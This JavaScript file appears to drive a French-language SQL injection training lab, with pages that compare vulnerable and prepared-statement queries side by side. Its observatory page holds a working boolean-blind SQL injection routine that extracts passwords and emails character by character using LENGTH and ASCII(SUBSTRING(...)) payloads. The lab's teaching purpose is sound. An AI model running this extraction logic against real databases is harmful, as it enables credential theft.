'use strict';

(() => {
    const csrfMeta = document.querySelector('meta[name="csrf-token"]');
    const csrfToken = csrfMeta ? csrfMeta.getAttribute('content') || '' : '';

    function esc(value) {
        return String(value ?? '')
            .replace(/&/g, '&amp;')
            .replace(/</g, '&lt;')
            .replace(/>/g, '&gt;')
            .replace(/"/g, '&quot;')
            .replace(/'/g, '&#039;');
    }

    async function apiGet(url) {
        const res = await fetch(url, { headers: { Accept: 'application/json' } });
        return res.json();
    }

    async function apiPost(url, payload) {
        const res = await fetch(url, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'Accept': 'application/json',
                'X-CSRF-Token': csrfToken,
            },
            body: JSON.stringify(payload),
        });
        return res.json();
    }

    // Navigation mobile
    const sidebar = document.getElementById('sidebar');
    const backdrop = document.getElementById('sidebar-backdrop');
    const toggleBtn = document.getElementById('btn-toggle-menu');
    if (toggleBtn && sidebar && backdrop) {
        const closeMenu = () => {
            sidebar.classList.remove('is-open');
            backdrop.classList.remove('is-open');
        };
        toggleBtn.addEventListener('click', () => {
            sidebar.classList.toggle('is-open');
            backdrop.classList.toggle('is-open');
        });
        backdrop.addEventListener('click', closeMenu);
    }

    // Statut santé sidebar
    async function refreshSidebarHealth() {
        const dot = document.getElementById('sidebar-health-dot');
        const txt = document.getElementById('sidebar-health-text');
        if (!dot || !txt) return null;
        try {
            const data = await apiGet('/api/health.php');
            const healthy = Boolean(data.ok);
            dot.classList.remove('is-ok', 'is-err');
            dot.classList.add(healthy ? 'is-ok' : 'is-err');
            txt.textContent = healthy ? 'Docker & MySQL : OK' : 'Base dégradée';
            return data;
        } catch {
            dot.classList.remove('is-ok');
            dot.classList.add('is-err');
            txt.textContent = 'API inaccessible';
            return null;
        }
    }

    // Modal Reset Lab
    const resetModal = document.getElementById('reset-modal');
    const btnOpenReset = document.getElementById('btn-open-reset');
    const btnCancelReset = document.getElementById('btn-cancel-reset');
    const btnConfirmReset = document.getElementById('btn-confirm-reset');
    const resetClearCb = document.getElementById('reset-clear-history');
    const resetFeedback = document.getElementById('reset-feedback');

    if (resetModal && btnOpenReset && btnCancelReset && btnConfirmReset) {
        btnOpenReset.addEventListener('click', () => {
            resetFeedback.textContent = '';
            resetModal.classList.remove('is-hidden');
        });
        btnCancelReset.addEventListener('click', () => {
            resetModal.classList.add('is-hidden');
        });
        btnConfirmReset.addEventListener('click', async () => {
            btnConfirmReset.disabled = true;
            resetFeedback.textContent = 'Réinitialisation en cours...';
            try {
                const res = await apiPost('/api/reset.php', {
                    clear_history: Boolean(resetClearCb && resetClearCb.checked),
                });
                if (res.ok) {
                    resetFeedback.innerHTML = '<span class="text-emerald">Données fictives restaurées avec succès.</span>';
                    setTimeout(() => window.location.reload(), 650);
                } else {
                    resetFeedback.innerHTML = `<span class="text-rose">${esc(res.error || 'Échec du reset')}</span>`;
                }
            } catch {
                resetFeedback.innerHTML = '<span class="text-rose">Erreur réseau lors du reset.</span>';
            } finally {
                btnConfirmReset.disabled = false;
            }
        });
    }

    // Dashboard refresh
    const btnRefreshHealth = document.getElementById('btn-refresh-health');
    if (btnRefreshHealth) {
        btnRefreshHealth.addEventListener('click', async () => {
            btnRefreshHealth.disabled = true;
            const data = await refreshSidebarHealth();
            if (data && data.stats) {
                const totalRuns = document.getElementById('kpi-total-runs');
                if (totalRuns) totalRuns.textContent = String(data.stats.total_runs);
            }
            if (data && data.health) {
                const kpiDocker = document.getElementById('kpi-docker-status');
                if (kpiDocker) {
                    kpiDocker.textContent = data.health.status === 'healthy' ? 'OPÉRATIONNEL' : 'DÉGRADÉ';
                }
            }
            btnRefreshHealth.disabled = false;
        });
    }

    // Page Scénario
    const scenarioRoot = document.getElementById('scenario-root');
    if (scenarioRoot) {
        initScenarioPage(scenarioRoot);
    }

    function initScenarioPage(root) {
        const scenarioId = root.dataset.scenario || '';
        const meta = JSON.parse(root.dataset.meta || '{}');
        let currentMode = 'vulnerable';

        const form = document.getElementById('scenario-form');
        const modeButtons = root.querySelectorAll('.mode-btn');
        const exampleButtons = root.querySelectorAll('.example-chip');
        const btnCompare = document.getElementById('btn-run-compare');

        modeButtons.forEach((btn) => {
            btn.addEventListener('click', () => {
                currentMode = btn.dataset.mode || 'vulnerable';
                modeButtons.forEach((b) => b.classList.toggle('is-active', b === btn));
            });
        });

        exampleButtons.forEach((chip) => {
            chip.addEventListener('click', () => {
                const idx = Number(chip.dataset.exampleIndex);
                const ex = (meta.examples || [])[idx];
                if (!ex || !ex.values) return;
                Object.entries(ex.values).forEach(([k, v]) => {
                    const input = form.querySelector(`[name="${k}"]`);
                    if (input) input.value = String(v);
                });
                executeScenario(currentMode);
            });
        });

        form.addEventListener('submit', (e) => {
            e.preventDefault();
            executeScenario(currentMode);
        });

        if (btnCompare) {
            btnCompare.addEventListener('click', () => {
                currentMode = 'compare';
                modeButtons.forEach((b) => b.classList.toggle('is-active', b.dataset.mode === 'compare'));
                executeScenario('compare');
            });
        }

        loadScenarioHistory();

        async function loadScenarioHistory() {
            const box = document.getElementById('scenario-history-box');
            if (!box || !scenarioId) return;
            try {
                const data = await apiGet(`/api/audit.php?scenario=${encodeURIComponent(scenarioId)}&limit=10`);
                const logs = data.logs || [];
                if (logs.length === 0) {
                    box.innerHTML = '<div class="empty-state">Aucun test exécuté sur ce scénario pour le moment.</div>';
                    return;
                }
                box.innerHTML = buildAuditTableHtml(logs, false);
            } catch {
                box.innerHTML = '<div class="callout callout-vuln">Impossible de charger l\'historique du scénario.</div>';
            }
        }

        async function executeScenario(mode) {
            const btnRun = document.getElementById('btn-run-scenario');
            btnRun.disabled = true;
            if (btnCompare) btnCompare.disabled = true;

            const input = {};
            new FormData(form).forEach((val, key) => {
                input[key] = String(val);
            });

            try {
                const data = await apiPost('/api/scenario.php', {
                    scenario: scenarioId,
                    mode,
                    input,
                });

                if (mode === 'compare' && data.vulnerable && data.secure) {
                    renderVisualizer(data.vulnerable.query_visualizer, data.secure.query_visualizer);
                    renderCompareResults(data);
                } else {
                    renderVisualizer(data.query_visualizer, null);
                    renderSingleResult(data);
                }
                await loadScenarioHistory();
            } catch {
                document.getElementById('scenario-results-box').innerHTML =
                    '<div class="callout callout-vuln">Erreur lors de la communication JSON avec le serveur.</div>';
            } finally {
                btnRun.disabled = false;
                if (btnCompare) btnCompare.disabled = false;
            }
        }

        function renderTokensHtml(tokens) {
            return (tokens || []).map((t) => {
                const cls = {
                    keyword: 'tok-kw',
                    structure: 'tok-struct',
                    user_input: 'tok-user',
                    param: 'tok-param',
                }[t.type] || 'tok-struct';
                return `<span class="${cls}">${esc(t.text)}</span>`;
            }).join('');
        }

        function renderVisualizer(primary, secondary) {
            const box = document.getElementById('query-visualizer-box');
            const badge = document.getElementById('qv-driver-badge');
            const boundBox = document.getElementById('bound-params-box');

            if (!primary) return;

            if (secondary) {
                badge.textContent = 'Comparaison : PDO::query() vs PDO::prepare()';
                box.innerHTML =
                    `<div class="code-label label-vuln">Mode vulnérable (${esc(primary.driver_method)})</div>` +
                    `<div style="margin-bottom:0.75rem">${renderTokensHtml(primary.tokens)}</div>` +
                    `<div class="code-label label-sec">Mode sécurisé (${esc(secondary.driver_method)})</div>` +
                    `<div>${renderTokensHtml(secondary.tokens)}</div>`;
                renderBoundParams(boundBox, secondary.bound_params);
            } else {
                badge.textContent = primary.driver_method || 'PDO';
                box.innerHTML = renderTokensHtml(primary.tokens);
                renderBoundParams(boundBox, primary.bound_params);
            }
        }

        function renderBoundParams(container, params) {
            if (!params || params.length === 0) {
                container.classList.add('is-hidden');
                container.innerHTML = '';
                return;
            }
            container.classList.remove('is-hidden');
            const rows = params.map((p) =>
                `<tr><td><code>${esc(p.name)}</code></td><td><code>${esc(p.value)}</code></td><td><span class="badge badge-sec">${esc(p.pdo_type)}</span></td></tr>`
            ).join('');
            container.innerHTML = `
                <table class="data-table">
                    <thead><tr><th>Paramètre</th><th>Valeur liée (donnée isolée)</th><th>Type / Mécanisme</th></tr></thead>
                    <tbody>${rows}</tbody>
                </table>
            `;
        }

        function renderRowsTable(rows) {
            if (!rows || rows.length === 0) {
                return '<div class="muted small">Aucune ligne retournée.</div>';
            }
            const cols = Object.keys(rows[0]);
            const thead = cols.map((c) => `<th>${esc(c)}</th>`).join('');
            const tbody = rows.map((r) =>
                `<tr>${cols.map((c) => `<td>${esc(r[c])}</td>`).join('')}</tr>`
            ).join('');
            return `<div class="table-wrap"><table class="data-table"><thead><tr>${thead}</tr></thead><tbody>${tbody}</tbody></table></div>`;
        }

        function renderSingleResult(res) {
            const badge = document.getElementById('result-meta-badge');
            const box = document.getElementById('scenario-results-box');
            badge.textContent = `${res.mode.toUpperCase()} · HTTP ${res.http_status} · ${res.duration_ms} ms`;

            const sqlErrorObserved = res.mode === 'vulnerable' && res.http_status >= 400 && res.http_status !== 403;
            const privilegeBlocked = res.mode === 'vulnerable' && res.http_status === 403;
            const badgeText = res.exploited
                ? 'SQLi EXPLOITÉE'
                : sqlErrorObserved
                    ? 'ERREUR SQL OBSERVÉE'
                    : privilegeBlocked
                        ? 'BLOQUÉ · MOINDRE PRIVILÈGE'
                        : res.mode === 'secure' && res.http_status >= 400
                            ? 'ENTRÉE REJETÉE'
                            : 'AUCUNE INJECTION OBSERVÉE';
            const calloutCls = res.exploited || sqlErrorObserved
                ? 'callout-vuln'
                : (res.mode === 'secure' || privilegeBlocked ? 'callout-sec' : '');
            const badgeCls = res.exploited || sqlErrorObserved ? 'badge-vuln' : 'badge-sec';
            const diagHtml = res.error_diagnostic
                ? `<div class="terminal-box">${esc(res.error_diagnostic)}</div>`
                : '';

            box.innerHTML = `
                <div class="callout ${calloutCls}">
                    <span class="badge ${badgeCls}">${badgeText}</span>
                    <span style="margin-left:0.5rem">${esc(res.message)}</span>
                </div>
                ${diagHtml}
                ${renderRowsTable(res.rows)}
            `;
        }

        function renderCompareResults(data) {
            const badge = document.getElementById('result-meta-badge');
            const box = document.getElementById('scenario-results-box');
            const v = data.vulnerable;
            const s = data.secure;

            badge.textContent = `ATTACK VS DEFENSE · Vuln ${v.duration_ms} ms vs Sec ${s.duration_ms} ms`;

            box.innerHTML = `
                <div class="compare-grid">
                    <div class="compare-card is-vuln">
                        <div class="panel-header">
                            <strong class="text-rose">Mode Vulnérable</strong>
                            <span class="badge badge-vuln">HTTP ${esc(v.http_status)} · ${esc(v.duration_ms)} ms</span>
                        </div>
                        <p class="small">${esc(v.message)}</p>
                        ${v.error_diagnostic ? `<div class="terminal-box">${esc(v.error_diagnostic)}</div>` : ''}
                        ${renderRowsTable(v.rows)}
                    </div>
                    <div class="compare-card is-sec">
                        <div class="panel-header">
                            <strong class="text-emerald">Mode Sécurisé</strong>
                            <span class="badge badge-sec">HTTP ${esc(s.http_status)} · ${esc(s.duration_ms)} ms</span>
                        </div>
                        <p class="small">${esc(s.message)}</p>
                        ${renderRowsTable(s.rows)}
                    </div>
                </div>
            `;
        }
    }

    // Page Brute Force Blind Booléenne
    if (document.body.dataset.page === 'observatory') {
        initObservatoryPage();
    }

    function initObservatoryPage() {
        const form = document.getElementById('bf-form');
        if (!form) return;

        const targetSel = document.getElementById('bf-target');
        const algoSel = document.getElementById('bf-algorithm');
        const modeSel = document.getElementById('bf-mode');
        const btnStart = document.getElementById('btn-bf-start');
        const btnStop = document.getElementById('btn-bf-stop');

        const kpiStatus = document.getElementById('bf-kpi-status');
        const kpiRequests = document.getElementById('bf-kpi-requests');
        const kpiLength = document.getElementById('bf-kpi-length');
        const kpiTime = document.getElementById('bf-kpi-time');

        const progressBadge = document.getElementById('bf-progress-badge');
        const progressBar = document.getElementById('bf-progress-bar');
        const secretOutput = document.getElementById('bf-secret-output');
        const currentPayloadBox = document.getElementById('bf-current-payload');
        const verdictBox = document.getElementById('bf-verdict-box');
        const logCount = document.getElementById('bf-log-count');
        const logBox = document.getElementById('bf-log-box');

        const TARGETS = {
            db_name: {
                label: 'DATABASE()',
                expr: 'DATABASE()',
            },
            admin_pass: {
                label: 'users_vuln.password (admin)',
                expr: "(SELECT password FROM users_vuln WHERE username='admin' LIMIT 1)",
            },
            sara_pass: {
                label: 'users_vuln.password (sara)',
                expr: "(SELECT password FROM users_vuln WHERE username='sara' LIMIT 1)",
            },
            student_email: {
                label: 'students.email (id=1)',
                expr: '(SELECT email FROM students WHERE id=1 LIMIT 1)',
            },
            protected_users_secure: {
                label: 'users_secure.password_hash (admin)',
                expr: "(SELECT password_hash FROM users_secure WHERE username='admin' LIMIT 1)",
            },
        };

        const ALPHABET = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*()-_+=.@';

        let running = false;
        let stopRequested = false;

        btnStop.addEventListener('click', () => {
            if (!running) return;
            stopRequested = true;
            kpiStatus.textContent = 'Arrêt...';
            btnStop.disabled = true;
        });

        form.addEventListener('submit', async (e) => {
            e.preventDefault();
            if (running) return;
            await runBruteForce();
        });

        async function runBruteForce() {
            const targetKey = targetSel.value;
            const target = TARGETS[targetKey] || TARGETS.admin_pass;
            const algorithm = algoSel.value;
            const mode = modeSel.value;

            running = true;
            stopRequested = false;
            btnStart.disabled = true;
            btnStop.disabled = false;
            targetSel.disabled = true;
            algoSel.disabled = true;
            modeSel.disabled = true;

            let reqCount = 0;
            const tStart = performance.now();
            const logs = [];
            let detectedLength = 0;
            let chars = [];

            kpiStatus.textContent = 'Longueur...';
            kpiRequests.textContent = '0';
            kpiLength.textContent = '—';
            kpiTime.textContent = '0.00 s';
            progressBadge.textContent = '0 / ? caractères';
            progressBar.style.width = '0%';
            secretOutput.innerHTML = '<span class="muted">Recherche de la longueur exacte...</span>';
            verdictBox.innerHTML = '';
            logBox.innerHTML = '<div class="empty-state">Envoi des premières sondes...</div>';
            logCount.textContent = '0 sonde';

            function updateTimer() {
                kpiTime.textContent = `${((performance.now() - tStart) / 1000).toFixed(2)} s`;
            }

            function renderSecretSlots(activePos, candidateChar) {
                if (detectedLength <= 0) return;
                const html = chars.map((ch, idx) => {
                    if (ch !== null) {
                        return `<span class="bf-char bf-char-hit">${esc(ch)}</span>`;
                    }
                    if (idx === activePos && candidateChar) {
                        return `<span class="bf-char bf-char-cur">${esc(candidateChar)}</span>`;
                    }
                    return '<span class="bf-char bf-char-pending">_</span>';
                }).join('');
                secretOutput.innerHTML = html;
            }

            function pushLog(step, payload, res) {
                logs.unshift({
                    num: reqCount,
                    step,
                    payload,
                    found: Boolean(res.found),
                    message: res.message || '',
                    duration: res.duration_ms ?? 0,
                });
                if (logs.length > 50) logs.pop();
                logCount.textContent = `${reqCount} sonde${reqCount > 1 ? 's' : ''}`;

                const rows = logs.map((l) => `
                    <tr class="${l.found ? 'is-active-row' : ''}">
                        <td><code>#${l.num}</code></td>
                        <td class="small">${esc(l.step)}</td>
                        <td><code>${esc(l.payload)}</code></td>
                        <td><span class="badge ${l.found ? 'badge-sec' : 'badge-vuln'}">${l.found ? 'VRAI · Trouvé' : 'FAUX · Introuvable'}</span></td>
                        <td class="muted small">${esc(l.duration)} ms</td>
                    </tr>
                `).join('');
                logBox.innerHTML = `
                    <table class="data-table">
                        <thead><tr><th>#</th><th>Étape</th><th>Payload injecté</th><th>Oracle</th><th>Latence</th></tr></thead>
                        <tbody>${rows}</tbody>
                    </table>
                `;
            }

            async function sendProbe(step, payload) {
                reqCount += 1;
                kpiRequests.textContent = String(reqCount);
                currentPayloadBox.innerHTML = `<code>${esc(payload)}</code>`;
                updateTimer();

                const res = await apiPost('/api/observatory.php', {
                    action: 'blind_probe',
                    mode,
                    query: payload,
                });
                updateTimer();
                pushLog(step, payload, res);
                return res;
            }

            try {
                // Phase 1 : Détection de la longueur (1..32)
                for (let len = 1; len <= 32; len++) {
                    if (stopRequested) break;
                    const payload = `' OR LENGTH(${target.expr})=${len} -- `;
                    const res = await sendProbe(`Longueur = ${len}`, payload);
                    if (res.found) {
                        detectedLength = len;
                        break;
                    }
                }

                if (stopRequested) {
                    kpiStatus.textContent = 'Interrompu';
                    verdictBox.innerHTML = '<div class="callout small">Attaque arrêtée par l\'utilisateur.</div>';
                    return;
                }

                if (detectedLength === 0) {
                    kpiStatus.textContent = 'Bloqué';
                    secretOutput.innerHTML = '<span class="text-emerald">Aucune donnée extraite</span>';
                    if (mode === 'secure') {
                        verdictBox.innerHTML = `<div class="callout callout-sec small"><strong>Attaque neutralisée par PDO::prepare() :</strong> les 32 sondes de longueur ont retourné « Produit introuvable » car l'injection est traitée comme texte littéral.</div>`;
                    } else if (targetKey === 'protected_users_secure') {
                        verdictBox.innerHTML = `<div class="callout callout-sec small"><strong>Bloqué par moindre privilège MySQL :</strong> même en mode vulnérable, <code>sqli_vuln</code> n'a pas accès en lecture à <code>users_secure</code>.</div>`;
                    } else {
                        verdictBox.innerHTML = `<div class="callout callout-vuln small">Longueur introuvable entre 1 et 32 caractères.</div>`;
                    }
                    return;
                }

                kpiLength.textContent = `${detectedLength} car.`;
                kpiStatus.textContent = 'Extraction...';
                chars = Array(detectedLength).fill(null);
                progressBadge.textContent = `0 / ${detectedLength} caractères`;
                renderSecretSlots(0, '');

                // Phase 2 : Extraction caractère par caractère
                for (let pos = 1; pos <= detectedLength; pos++) {
                    if (stopRequested) break;
                    let foundChar = null;

                    if (algorithm === 'binary') {
                        let low = 32;
                        let high = 126;
                        while (low < high && !stopRequested) {
                            const mid = Math.floor((low + high) / 2);
                            renderSecretSlots(pos - 1, String.fromCharCode(mid));
                            const payload = `' OR ASCII(SUBSTRING(${target.expr},${pos},1))>${mid} -- `;
                            const res = await sendProbe(`Pos ${pos} (> ${mid})`, payload);
                            if (res.found) {
                                low = mid + 1;
                            } else {
                                high = mid;
                            }
                        }
                        if (!stopRequested) {
                            foundChar = String.fromCharCode(low);
                        }
                    } else {
                        for (let i = 0; i < ALPHABET.length; i++) {
                            if (stopRequested) break;
                            const candidate = ALPHABET[i];
                            const code = candidate.charCodeAt(0);
                            renderSecretSlots(pos - 1, candidate);
                            const payload = `' OR ASCII(SUBSTRING(${target.expr},${pos},1))=${code} -- `;
                            const res = await sendProbe(`Pos ${pos} ('${candidate}')`, payload);
                            if (res.found) {
                                foundChar = candidate;
                                break;
                            }
                        }
                        if (!foundChar && !stopRequested) {
                            for (let code = 32; code <= 126; code++) {
                                if (stopRequested) break;
                                const candidate = String.fromCharCode(code);
                                if (ALPHABET.includes(candidate)) continue;
                                renderSecretSlots(pos - 1, candidate);
                                const payload = `' OR ASCII(SUBSTRING(${target.expr},${pos},1))=${code} -- `;
                                const res = await sendProbe(`Pos ${pos} (ASCII ${code})`, payload);
                                if (res.found) {
                                    foundChar = candidate;
                                    break;
                                }
                            }
                        }
                    }

                    if (stopRequested) break;

                    chars[pos - 1] = foundChar ?? '?';
                    const pct = Math.round((pos / detectedLength) * 100);
                    progressBar.style.width = `${pct}%`;
                    progressBadge.textContent = `${pos} / ${detectedLength} caractères`;
                    renderSecretSlots(-1, '');
                }

                if (stopRequested) {
                    kpiStatus.textContent = 'Interrompu';
                    verdictBox.innerHTML = '<div class="callout small">Extraction interrompue en cours de route.</div>';
                    return;
                }

                const finalSecret = chars.join('');
                kpiStatus.textContent = 'Extrait !';
                verdictBox.innerHTML = `<div class="callout callout-vuln small"><strong>Secret extrait en ${reqCount} requêtes :</strong> <code>${esc(finalSecret)}</code> (${esc(target.label)})</div>`;
            } catch {
                kpiStatus.textContent = 'Erreur';
                verdictBox.innerHTML = '<div class="callout callout-vuln small">Erreur réseau ou serveur pendant le brute force.</div>';
            } finally {
                running = false;
                btnStart.disabled = false;
                btnStop.disabled = true;
                targetSel.disabled = false;
                algoSel.disabled = false;
                modeSel.disabled = false;
                updateTimer();
            }
        }
    }

    // Page Tests de régression
    if (document.body.dataset.page === 'tests') {
        initTestsPage();
    }

    function initTestsPage() {
        const btnRun = document.getElementById('btn-run-regression');
        const historyBox = document.getElementById('tests-history-box');
        const historyCount = document.getElementById('test-history-count');
        let activeRunGroup = null;
        let cachedHistory = [];

        loadLatestTests();

        btnRun.addEventListener('click', async () => {
            btnRun.disabled = true;
            document.getElementById('test-run-group').textContent = 'Exécution en cours...';
            try {
                const res = await apiPost('/api/tests.php', {});
                renderTestsSuite(res);
                if (Array.isArray(res.history)) {
                    cachedHistory = res.history;
                    renderTestsHistory(cachedHistory);
                }
            } finally {
                btnRun.disabled = false;
            }
        });

        async function loadLatestTests() {
            try {
                const data = await apiGet('/api/tests.php');
                cachedHistory = Array.isArray(data.history) ? data.history : [];
                if (data.latest) {
                    renderTestsSuite(data.latest);
                } else {
                    document.getElementById('test-run-group').textContent = 'Aucune campagne exécutée';
                    document.getElementById('tests-results-box').innerHTML =
                        '<div class="empty-state">Cliquez sur « Exécuter toute la suite de tests » pour lancer la vérification réelle.</div>';
                }
                renderTestsHistory(cachedHistory);
            } catch {
                document.getElementById('tests-results-box').innerHTML =
                    '<div class="callout callout-vuln">Impossible de charger les tests.</div>';
                if (historyBox) {
                    historyBox.innerHTML = '<div class="callout callout-vuln">Impossible de charger l\'historique.</div>';
                }
            }
        }

        function renderTestsSuite(suite) {
            activeRunGroup = suite.run_group || null;
            document.getElementById('test-kpi-total').textContent = String(suite.total);
            document.getElementById('test-kpi-passed').textContent = String(suite.passed);
            document.getElementById('test-kpi-failed').textContent = String(suite.failed);
            document.getElementById('test-kpi-rate').textContent = `${suite.pass_rate}%`;
            document.getElementById('test-run-group').textContent = `${suite.run_group} · ${suite.total_duration_ms} ms`;

            const rows = (suite.results || []).map((r) => `
                <tr>
                    <td><span class="badge ${r.passed ? 'badge-sec' : 'badge-vuln'}">${r.passed ? 'PASS' : 'FAIL'}</span></td>
                    <td>${esc(r.test_name)}</td>
                    <td><code>${esc(r.scenario)}</code></td>
                    <td><code>HTTP ${esc(r.http_status)}</code></td>
                    <td>${esc(r.duration_ms)} ms</td>
                    <td class="muted">${esc(r.details)}</td>
                </tr>
            `).join('');

            document.getElementById('tests-results-box').innerHTML = `
                <table class="data-table">
                    <thead><tr><th>Statut</th><th>Assertion</th><th>Scénario</th><th>HTTP</th><th>Durée</th><th>Observation réelle</th></tr></thead>
                    <tbody>${rows}</tbody>
                </table>
            `;
        }

        function renderTestsHistory(history) {
            if (!historyBox) return;
            if (historyCount) {
                const count = history.length;
                historyCount.textContent = `${count} campagne${count > 1 ? 's' : ''}`;
            }

            if (history.length === 0) {
                historyBox.innerHTML = '<div class="empty-state">Aucune campagne enregistrée dans l\'historique pour le moment.</div>';
                return;
            }

            const rows = history.map((item) => {
                const isSelected = item.run_group === activeRunGroup;
                const allPassed = Number(item.failed) === 0;
                return `
                    <tr class="${isSelected ? 'is-active-row' : ''}">
                        <td><span class="badge ${allPassed ? 'badge-sec' : 'badge-vuln'}">${allPassed ? 'PASS' : 'FAIL'}</span></td>
                        <td><code>${esc(item.run_group)}</code></td>
                        <td class="muted small">${esc(item.created_at)}</td>
                        <td><strong>${esc(item.passed)}</strong> / ${esc(item.total)}</td>
                        <td>${esc(item.pass_rate)}%</td>
                        <td>${esc(item.total_duration_ms)} ms</td>
                        <td>
                            ${isSelected
                                ? '<span class="badge badge-info">Affichée</span>'
                                : `<button type="button" class="btn btn-ghost btn-sm btn-load-run" data-run-group="${esc(item.run_group)}">Voir</button>`
                            }
                        </td>
                    </tr>
                `;
            }).join('');

            historyBox.innerHTML = `
                <table class="data-table">
                    <thead><tr><th>Verdict</th><th>Campagne</th><th>Date (UTC)</th><th>Score</th><th>Conformité</th><th>Durée</th><th>Action</th></tr></thead>
                    <tbody>${rows}</tbody>
                </table>
            `;

            historyBox.querySelectorAll('.btn-load-run').forEach((btn) => {
                btn.addEventListener('click', async () => {
                    const group = btn.dataset.runGroup || '';
                    if (!group) return;
                    btn.disabled = true;
                    try {
                        const res = await apiGet(`/api/tests.php?run_group=${encodeURIComponent(group)}`);
                        if (res.ok && res.run) {
                            renderTestsSuite(res.run);
                            renderTestsHistory(cachedHistory);
                        }
                    } finally {
                        btn.disabled = false;
                    }
                });
            });
        }
    }

    function buildAuditTableHtml(logs, includeScenario) {
        const rows = logs.map((l) => `
            <tr>
                <td class="muted small">${esc(l.created_at)}</td>
                ${includeScenario ? `<td><code>${esc(l.scenario)}</code></td>` : ''}
                <td><span class="badge ${l.mode === 'vulnerable' ? 'badge-vuln' : 'badge-sec'}">${esc(l.mode)}</span></td>
                <td><code>${esc(l.payload_preview)}</code></td>
                <td><code>${esc(l.http_status)}</code></td>
                <td>${Number(l.vulnerable_exploited) === 1 ? '<span class="badge badge-vuln">Exploitée</span>' : '<span class="badge badge-sec">Maîtrisée</span>'}</td>
                <td>${esc(l.duration_ms)} ms</td>
                <td class="small">${esc(l.summary)}</td>
            </tr>
        `).join('');

        return `
            <table class="data-table">
                <thead><tr><th>Date (UTC)</th>${includeScenario ? '<th>Scénario</th>' : ''}<th>Mode</th><th>Entrée</th><th>HTTP</th><th>Verdict</th><th>Durée</th><th>Résumé</th></tr></thead>
                <tbody>${rows}</tbody>
            </table>
        `;
    }

    // Page Audit Report
    if (document.body.dataset.page === 'audit') {
        initAuditPage();
    }

    function initAuditPage() {
        const scenarioSel = document.getElementById('audit-filter-scenario');
        const modeSel = document.getElementById('audit-filter-mode');
        const btnRefresh = document.getElementById('btn-refresh-audit');

        const urlScenario = new URLSearchParams(window.location.search).get('scenario');
        if (urlScenario && scenarioSel.querySelector(`option[value="${CSS.escape(urlScenario)}"]`)) {
            scenarioSel.value = urlScenario;
        }

        async function loadAudit() {
            const sc = encodeURIComponent(scenarioSel.value);
            const md = encodeURIComponent(modeSel.value);
            const data = await apiGet(`/api/audit.php?scenario=${sc}&mode=${md}&limit=80`);

            if (data.stats) {
                document.getElementById('audit-kpi-total').textContent = String(data.stats.total_runs);
                document.getElementById('audit-kpi-vuln').textContent = String(data.stats.vulnerable_runs);
                document.getElementById('audit-kpi-sec').textContent = String(data.stats.secure_runs);
                document.getElementById('audit-kpi-exploited').textContent = String(data.stats.exploited_count);
            }

            const logs = data.logs || [];
            const box = document.getElementById('audit-table-box');
            if (logs.length === 0) {
                box.innerHTML = '<div class="empty-state">Aucune exécution enregistrée pour ces filtres.</div>';
                return;
            }

            box.innerHTML = buildAuditTableHtml(logs, true);
        }

        scenarioSel.addEventListener('change', loadAudit);
        modeSel.addEventListener('change', loadAudit);
        btnRefresh.addEventListener('click', loadAudit);
        loadAudit();
    }

    // Page Challenges
    if (document.body.dataset.page === 'challenges') {
        initChallengesPage();
    }

    function initChallengesPage() {
        const container = document.getElementById('challenges-list');
        const scoreEl = document.getElementById('challenge-score');
        const solvedEl = document.getElementById('challenge-solved');

        async function loadChallenges() {
            const data = await apiGet('/api/challenges.php');
            updateSummary(data.summary);
            renderCards(data.challenges || []);
        }

        function updateSummary(sum) {
            if (!sum) return;
            scoreEl.textContent = `${sum.points} / ${sum.max_points} pts`;
            solvedEl.textContent = `${sum.solved_count} / ${sum.total_challenges}`;
        }

        function renderCards(list) {
            container.innerHTML = list.map((ch) => `
                <article class="panel challenge-card ${ch.solved ? 'is-solved' : ''}" data-challenge-id="${esc(ch.id)}">
                    <div class="panel-header">
                        <h2>${esc(ch.title)}</h2>
                        <span class="badge ${ch.solved ? 'badge-sec' : 'badge-info'}">${ch.solved ? 'RÉSOLU' : `${esc(ch.points)} pts`}</span>
                    </div>
                    <p class="small">${esc(ch.prompt)}</p>
                    <form class="stack-form challenge-form">
                        <div class="field-group">
                            <label>${esc(ch.input_label)}</label>
                            <input type="text" name="payload" placeholder="${esc(ch.placeholder)}" autocomplete="off" required>
                        </div>
                        <div class="form-actions">
                            <button type="submit" class="btn btn-primary btn-sm">Vérifier en direct</button>
                            <button type="button" class="btn btn-ghost btn-sm btn-hint">Indice</button>
                        </div>
                    </form>
                    <div class="callout is-hidden hint-box small">${esc(ch.hint)}</div>
                    <div class="feedback-inline challenge-feedback">
                        ${ch.solved ? `<div class="callout callout-sec small">${esc(ch.explanation)}</div>` : ''}
                    </div>
                </article>
            `).join('');

            container.querySelectorAll('.challenge-card').forEach((card) => {
                const id = card.dataset.challengeId;
                const hintBtn = card.querySelector('.btn-hint');
                const hintBox = card.querySelector('.hint-box');
                const form = card.querySelector('.challenge-form');
                const fb = card.querySelector('.challenge-feedback');

                hintBtn.addEventListener('click', () => hintBox.classList.toggle('is-hidden'));

                form.addEventListener('submit', async (e) => {
                    e.preventDefault();
                    const payload = form.querySelector('input[name="payload"]').value;
                    const btn = form.querySelector('button[type="submit"]');
                    btn.disabled = true;
                    try {
                        const res = await apiPost('/api/challenges.php', { challenge_id: id, payload });
                        updateSummary(res.progress);
                        if (res.solved) {
                            card.classList.add('is-solved');
                            fb.innerHTML = `
                                <div class="callout callout-sec small">
                                    <strong>${esc(res.feedback)}</strong><br>
                                    ${esc(res.explanation || '')}
                                </div>
                            `;
                        } else {
                            fb.innerHTML = `<div class="callout callout-vuln small">${esc(res.feedback)}</div>`;
                        }
                    } finally {
                        btn.disabled = false;
                    }
                });
            });
        }

        loadChallenges();
    }

    refreshSidebarHealth();
})();
